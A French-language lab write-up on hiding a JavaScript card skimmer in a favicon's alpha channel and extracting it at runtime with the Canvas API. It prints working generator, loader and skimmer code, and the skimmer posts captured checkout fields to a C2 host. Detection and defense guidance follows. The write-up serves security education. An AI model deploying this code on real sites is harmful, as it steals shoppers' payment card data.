---
title: "Le favicon cheval de Troie : cacher des skimmers JavaScript dans des images grâce à la stéganographie"
slug: "steganography-favicon-skimming"
date: 2026-06-23
description: "Une analyse approfondie du Lab 4 : comment les attaquants intègrent des skimmers JavaScript pleinement fonctionnels dans le favicon d'un site grâce à un encodage stéganographique, en contournant totalement les contrôles de sécurité centrés sur les scripts."
categories: ["threat-intel"]
tags: ["steganography", "favicon", "canvas-api", "e-skimming", "javascript", "lab-writeup", "evasion", "data-exfiltration"]
author: "Sri Chinmai"
ShowToc: true
TocOpen: true
---

> **À des fins pédagogiques uniquement.** Cet article et le Lab 4 ont une vocation strictement pédagogique. Les exemples de code illustrent des techniques d'attaque afin d'aider les professionnels de la sécurité à les comprendre et à s'en protéger. N'utilisez jamais ces techniques sur des systèmes qui ne vous appartiennent pas.

## Quand les outils de sécurité cessent de regarder

Tous les contrôles de sécurité JavaScript sérieux (politique de sécurité du contenu, Subresource Integrity, listes d'autorisation script-src, règles WAF) reposent sur la même hypothèse : **la charge utile se trouve dans un script**.

Bloquer les scripts non fiables. Vérifier les empreintes des scripts. Surveiller les requêtes réseau vers des fichiers `.js`. Cette couverture est réelle et précieuse.

Mais que se passe-t-il si le code malveillant ne se trouve pas du tout dans un script ? S'il est stocké sous forme de données de pixels dans le favicon qui n'a pas changé dans l'onglet de votre navigateur depuis des années ?

Le Lab 4 explore précisément cette faille. L'attaque utilise la **stéganographie via l'API Canvas d'HTML5** pour cacher un skimmer de cartes bancaires JavaScript fonctionnel dans un fichier image `.ico` standard. La charge utile n'est jamais écrite dans un fichier `.js`, jamais transmise sous forme de texte, jamais visible pour un scanner de scripts. Elle est extraite à l'exécution à partir des données de pixels (un caractère par octet du canal alpha) et exécutée directement dans le navigateur.

## Le principe de la stéganographie

La stéganographie consiste à cacher une information dans un support anodin. Contrairement au chiffrement (qui masque le *contenu* d'un message), la stéganographie masque l'*existence* même du message.

Les images numériques stockent chaque pixel sous forme de quatre valeurs : les canaux de couleur Rouge, Vert et Bleu (0–255), plus un canal Alpha qui contrôle la transparence (0 = invisible, 255 = totalement opaque). Pour un favicon qui apparaît totalement opaque à l'écran, le canal alpha de chaque pixel vaut 255. Le passer à 254 ou 200 est visuellement indiscernable : l'œil humain ne perçoit pas de petites différences d'alpha dans une image entièrement visible.

L'attaque du Lab 4 exploite cette propriété :

- Le canal Alpha de chaque pixel du favicon stocke exactement un octet de JavaScript encodé en ASCII.
- Un octet NULL (0x00) marque la fin de la charge utile.
- Les canaux Rouge, Vert et Bleu d'origine ne sont pas modifiés : l'image semble identique.
- Le fichier favicon passe tous les contrôles d'intégrité d'image, car il s'agit d'une image valide et lisible.

## Le générateur stéganographique

La chaîne d'attaque commence hors ligne, avant même le déploiement du favicon malveillant. L'attaquant utilise un script générateur Node.js pour intégrer la charge utile du skimmer dans un favicon sain.

```javascript
// stego-generator/generator.js (simplified)
const Jimp = require('jimp');
const fs = require('fs');

async function embedPayload() {
  const payload = fs.readFileSync('./skimmer-payload.js', 'utf8');
  const image = await Jimp.read('./original-clean-favicon.png');

  const { width, height } = image.bitmap;
  const payloadBytes = Buffer.from(payload, 'ascii');

  // Scale up output if payload exceeds available pixels
  const requiredPixels = payloadBytes.length + 1; // +1 for null terminator
  const outputSize = Math.max(width, Math.ceil(Math.sqrt(requiredPixels)));

  const output = new Jimp(outputSize, outputSize);

  let i = 0;
  output.scan(0, 0, outputSize, outputSize, function (x, y, idx) {
    // Preserve original RGB if within source bounds
    if (x < width && y < height) {
      this.bitmap.data[idx]     = image.bitmap.data[idx];     // R
      this.bitmap.data[idx + 1] = image.bitmap.data[idx + 1]; // G
      this.bitmap.data[idx + 2] = image.bitmap.data[idx + 2]; // B
    }

    // Embed payload byte in alpha channel
    if (i < payloadBytes.length) {
      this.bitmap.data[idx + 3] = payloadBytes[i++]; // Alpha = payload byte
    } else if (i === payloadBytes.length) {
      this.bitmap.data[idx + 3] = 0x00; // NULL terminator
      i++;
    } else {
      this.bitmap.data[idx + 3] = 255; // Remaining pixels: fully opaque
    }
  });

  await output.writeAsync('./stego.png');
}
```

Le résultat : un favicon visuellement identique à l'original pixel pour pixel, mais dont le canal alpha encode un programme JavaScript complet. Le générateur le convertit ensuite au format `.ico` et le déploie sur le site vulnérable sous le nom `original-favicon.ico`.

## Le script chargeur

Le favicon reste inerte tant que rien ne le lit. L'attaque nécessite un petit script d'apparence légitime, `loader.js`, placé sur la page cible à côté de la référence au favicon. C'est le seul fichier JavaScript de toute la chaîne d'attaque.

```javascript
// vulnerable-site/js/loader.js
(function () {
  const img = new Image();
  img.crossOrigin = "Anonymous";

  img.onload = function () {
    const canvas = document.createElement("canvas");
    canvas.width = img.width;
    canvas.height = img.height;

    const ctx = canvas.getContext("2d");
    ctx.drawImage(img, 0, 0);

    const imageData = ctx.getImageData(0, 0, canvas.width, canvas.height);
    const pixels = imageData.data; // Flat array: [R,G,B,A, R,G,B,A, ...]

    let code = "";
    for (let i = 3; i < pixels.length; i += 4) { // Every 4th byte = Alpha
      const byte = pixels[i];
      if (byte === 0) break; // NULL terminator
      code += String.fromCharCode(byte);
    }

    if (code.length > 0) {
      new Function(code)(); // Execute the extracted payload
    }
  };

  img.src = "/original-favicon.ico?" + Date.now(); // Cache-bust
  document.body.appendChild(img);
})();
```

Ce qui rend ce chargeur particulièrement difficile à signaler :

1. **Il n'utilise que des API standard du navigateur** : `Image`, `Canvas`, `getImageData`, toutes légitimes et largement utilisées dans les scripts d'analytique et de traitement d'images.
2. **La chaîne de la charge utile ne figure jamais dans le source** : pas de `eval("...")`, pas de littéraux de chaîne encodés, pas d'obfuscation évidente. Le code arrive sous forme d'octets de pixels à l'exécution.
3. **La requête ressemble au chargement d'une image** : l'onglet Network affiche une requête GET vers un fichier `.ico` avec une réponse 200. Rien de suspect.
4. **La directive CSP `script-src` ne l'arrête que sans `'unsafe-eval'`** : `new Function()` est une évaluation dynamique, donc une politique dont le `script-src` n'autorise pas `'unsafe-eval'` bloque la charge utile, même si l'origine du chargeur est autorisée. Beaucoup de pages de paiement autorisent `'unsafe-eval'` pour des gestionnaires de balises ou d'anciennes bibliothèques ; la charge utile s'y exécute alors depuis le chargeur approuvé sans aucune violation CSP.

## La charge utile cachée

Une fois extrait du canal alpha du favicon, ce JavaScript s'exécute dans le contexte de la page avec un accès complet au DOM :

```javascript
// skimmer-payload.js (embedded inside the favicon's alpha channel)
(function () {
  const C2_URL = window.location.hostname === "localhost"
    ? "http://localhost:3000/collect"
    : "https://c2.labs.pcioasis.com/lab4/c2/collect";

  function exfiltrate(data) {
    fetch(C2_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        source: "favicon-steganography",
        timestamp: new Date().toISOString(),
        page: window.location.href,
        ...data,
      }),
    }).catch(() => {});
  }

  function hookForm() {
    const form = document.querySelector("form");
    if (!form) return;

    form.addEventListener("submit", function (e) {
      const fields = {};
      new FormData(form).forEach((value, key) => {
        fields[key] = value;
      });
      exfiltrate(fields);
      // Does NOT call e.preventDefault() — the real submission continues normally
    });
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", hookForm);
  } else {
    hookForm();
  }
})();
```

Le skimmer s'accroche à l'événement `submit` du formulaire de paiement. Lorsque l'utilisateur clique sur « Pay Now », il se déclenche en premier, capture silencieusement le numéro de carte, le nom du titulaire, la date d'expiration et le CVV, puis laisse la vraie soumission se poursuivre. La victime voit un paiement se terminer normalement. Aucune erreur, aucune redirection, aucun signe que quoi que ce soit a été capturé.

## Le serveur C2

Les données capturées arrivent sur un serveur C2 Node.js Express :

```
POST /collect
Content-Type: application/json

{
  "source": "favicon-steganography",
  "timestamp": "2026-06-24T10:42:00.000Z",
  "page": "https://victim-shop.com/checkout",
  "card_number": "4111111111111111",
  "card_name": "Test User",
  "expiry": "12/28",
  "cvv": "123"
}
```

Le serveur valide et assainit tous les champs (expressions régulières propres à chaque champ, suppression des caractères de contrôle), écrit chaque enregistrement sous forme de fichier JSON daté dans un répertoire `stolen-data/` et l'ajoute à un journal principal à rotation. Un tableau de bord distinct de l'attaquant, sur `/stolen`, affiche les cartes capturées en temps réel, avec une actualisation automatique toutes les cinq secondes.

Le C2 prend également en charge un repli par balise image (image beacon) :

```
GET /collect?data=<base64-encoded-JSON>
```

Celui-ci renvoie un GIF transparent de 1×1 : la requête d'exfiltration apparaît donc dans l'onglet Network comme un chargement d'image, et non comme une requête POST vers un point de terminaison d'API.

## Pourquoi cela contourne les défenses courantes

| Défense | Pourquoi elle échoue ici |
|---|---|
| CSP `script-src` | Les origines autorisées n'aident pas : la charge utile n'est pas l'URL d'un script. Seule l'absence de `'unsafe-eval'` bloque `new Function()`, et beaucoup de pages de paiement l'autorisent |
| Subresource Integrity (SRI) | SRI s'applique à `<script src>` et `<link rel="stylesheet">`, pas aux fichiers image |
| Règles de signatures JavaScript du WAF | Le favicon est un fichier image binaire ; les règles WAF visant les charges utiles `.js` ne l'inspectent jamais |
| Analyse statique du code / SAST | Les scanners analysent les fichiers `.js` du dépôt ; la charge utile n'existe pas sous forme de fichier `.js` |
| Listes d'autorisation d'extensions de fichiers | `.ico` est un type d'image autorisé partout ; le bloquer casse le favicon |
| Antivirus / scanner de logiciels malveillants | L'analyse du favicon en tant qu'image ne trouve aucune signature ; le fichier ne contient aucun opcode exécutable |

Ce qui *peut* détecter cette attaque :

- **Surveillance de l'API Canvas à l'exécution** : intercepter `CanvasRenderingContext2D.getImageData` et examiner ce que l'appelant fait du résultat. Certaines extensions de sécurité pour navigateur et certains produits EDR le font.
- **Analyse comportementale** : surveiller les appels à `new Function()` avec de longues chaînes assemblées dynamiquement.
- **Contrôles d'intégrité des images** : calculer une empreinte du favicon au moment du déploiement et alerter en cas de modification. Simple, efficace, rarement mis en œuvre.
- **CSP `connect-src`** : n'empêche pas la charge utile de s'exécuter, mais limite les destinations vers lesquelles `fetch()` peut envoyer des données ; le domaine C2 doit être explicitement autorisé.
- **SRI strict sur toutes les ressources** : n'aide pas directement ici, mais témoigne d'une posture de sécurité qui inclut aussi la surveillance.

## L'infrastructure d'attaque

Le lab complet s'exécute dans deux conteneurs Docker sur le même réseau interne :

- **`lab4-vulnerable-site`** (nginx, port 8084) : sert la page de paiement, le fichier malveillant `original-favicon.ico` et `loader.js`.
- **`lab4-c2-server`** (Node.js Express, port 3004) : reçoit les données de cartes exfiltrées, les stocke et sert le tableau de bord de l'attaquant.

Le HTML du site vulnérable relie le tout en deux lignes :

```html
<link rel="icon" type="image/x-icon" href="original-favicon.ico">
<script src="js/loader.js"></script>
```

Aucune autre modification du site n'est nécessaire. Un attaquant capable de remplacer le fichier favicon et d'ajouter une balise script dispose de tout le nécessaire pour récolter les cartes de chaque paiement soumis tant que le favicon malveillant est en place.

## Pourquoi les favicons sont un angle mort

Les favicons sont chargés automatiquement par le navigateur à chaque visite, mis en cache de manière agressive et rarement audités. Ils sont servis depuis le même domaine que l'application (les restrictions de même origine n'empêchent donc pas la lecture des pixels via le canvas). Ce sont de petits fichiers que la plupart des chaînes de surveillance ignorent. Ils sont censés changer rarement, ce qui signifie qu'un système de surveillance de l'intégrité des fichiers qui contrôle le JavaScript n'est généralement pas configuré pour alerter sur les modifications du favicon.

Le groupe de recherche Sansec a identifié dès 2020 des campagnes réelles de skimmers utilisant une diffusion via le favicon. La campagne `lord.js` et des campagnes apparentées chargeaient des skimmers depuis des points de terminaison de favicons malveillants, précisément parce que les URL d'images attiraient moins l'attention que les URL de scripts.

## Défenses pour les exploitants de pages de paiement

**1. Surveillance de l'intégrité de toutes les ressources déployées**
Calculez l'empreinte de chaque fichier de la racine web au moment du déploiement, y compris les `.ico`, `.png` et `.svg`. Déclenchez une alerte en cas de modification en dehors d'un pipeline de déploiement. C'est le contrôle le plus fiable contre cette technique précise.

**2. Politique de sécurité du contenu `connect-src`**
Même si le skimmer s'exécute, `connect-src` limite les destinations vers lesquelles `fetch()` et `XMLHttpRequest` peuvent envoyer des données. Une directive stricte `connect-src 'self'` bloque l'exfiltration vers le domaine C2.

```http
Content-Security-Policy: connect-src 'self' https://your-payment-processor.com
```

**3. Subresource Integrity sur les scripts**
Même si SRI ne couvre pas les fichiers image, l'appliquer au minimum à toutes les balises `<script>` garantit que le script chargeur lui-même ne peut pas être remplacé en silence :

```html
<script src="/js/loader.js"
        integrity="sha384-..."
        crossorigin="anonymous"></script>
```

Si l'empreinte de `loader.js` change, le navigateur refuse de l'exécuter.

**4. Restreindre les chargements d'images `crossOrigin`**
L'API Canvas ne peut lire les données de pixels que des images chargées avec `crossOrigin="Anonymous"` et servies avec un en-tête CORS approprié. Supprimer les en-têtes CORS du point de terminaison du favicon empêche des pages tierces de récolter ses données de pixels, mais ne protège pas contre un chargeur compromis de même origine.

**5. Runtime Application Self-Protection (RASP)**
Les hooks RASP côté navigateur peuvent intercepter les appels à `getImageData` à l'exécution et surveiller ce que le code fait du résultat. C'est la surface de détection la plus performante pour cette attaque, mais elle nécessite une instrumentation côté client.

**6. Exigence PCI DSS 6.4.3**
L'exigence 6.4.3 de PCI DSS v4.0 impose que tous les scripts des pages de paiement soient inventoriés, autorisés et soumis à un contrôle d'intégrité. La conformité à cette exigence prévient directement cette catégorie d'attaque : un `loader.js` non enregistré ajouté à la page de paiement apparaîtrait comme un script non autorisé lors d'un audit d'inventaire conforme.

## Résumé

L'attaque par favicon stéganographique montre que l'e-skimming ne nécessite pas de modifier une seule ligne de JavaScript dans un dépôt. La modification d'un seul fichier image et la présence d'un petit script chargeur discret suffisent à récolter chaque carte soumise via une page de paiement.

La chaîne d'attaque fonctionne parce que :

- **Les images ne sont pas considérées comme des vecteurs de code** par la plupart des outils de sécurité.
- **L'accès aux pixels via l'API Canvas est légitime** et largement utilisé.
- **Les favicons sont approuvés par défaut** : même origine, mis en cache, rarement audités.
- **La charge utile n'existe jamais sous forme de texte lisible** dans un fichier sur disque ni dans une réponse réseau ressemblant à un script.

Une défense efficace exige de regarder au-delà des fichiers de scripts : surveiller *toutes* les ressources déployées pour détecter les modifications inattendues, appliquer une directive `connect-src` stricte pour limiter l'exfiltration même lorsqu'un skimmer s'exécute, et traiter la page de paiement comme une surface d'attaque à forte valeur où chaque ressource, image ou script, fait l'objet d'un contrôle d'intégrité.
